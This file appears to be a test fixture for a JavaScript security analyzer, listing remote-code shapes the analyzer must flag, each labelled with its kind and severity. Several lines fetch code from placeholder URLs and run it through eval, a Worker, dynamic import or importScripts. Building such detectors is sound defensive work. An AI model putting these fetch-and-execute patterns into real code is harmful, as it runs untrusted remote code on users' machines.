// Control fixture. Each top-level statement here is a single
// remote-code shape that the analyzer must surface. Comments document
// which RemoteCodeKind each call should produce.

// Shape 1: nested-async fetch→eval — fetch_into_eval_shape, HIGH.
fetch('https://x.com/p').then(async (r) => {
  const code = await r.text();
  eval(code);
});

// Shape 2 (inline form): Worker constructed from fetch dataflow —
// fetch_into_eval_shape, HIGH.
new Worker(URL.createObjectURL(new Blob([await fetch('https://x.com/code.js').then((r) => r.text())])));

// Shape 3a: setTimeout with string first arg — setTimeout_string_eval, HIGH.
setTimeout('console.log(1)', 100);

// Shape 3b: setInterval with string first arg — setTimeout_string_eval, HIGH.
setInterval('doThing()', 1000);

// Shape 5: template-literal remote import — dynamic_import_remote_url, LOW.
const v = '1';
import(`https://cdn.example/lib-${v}.js`);

// Shape 6: importScripts with literal remote URL — remote_worker, HIGH.
importScripts('https://cdn.example/lib.js');
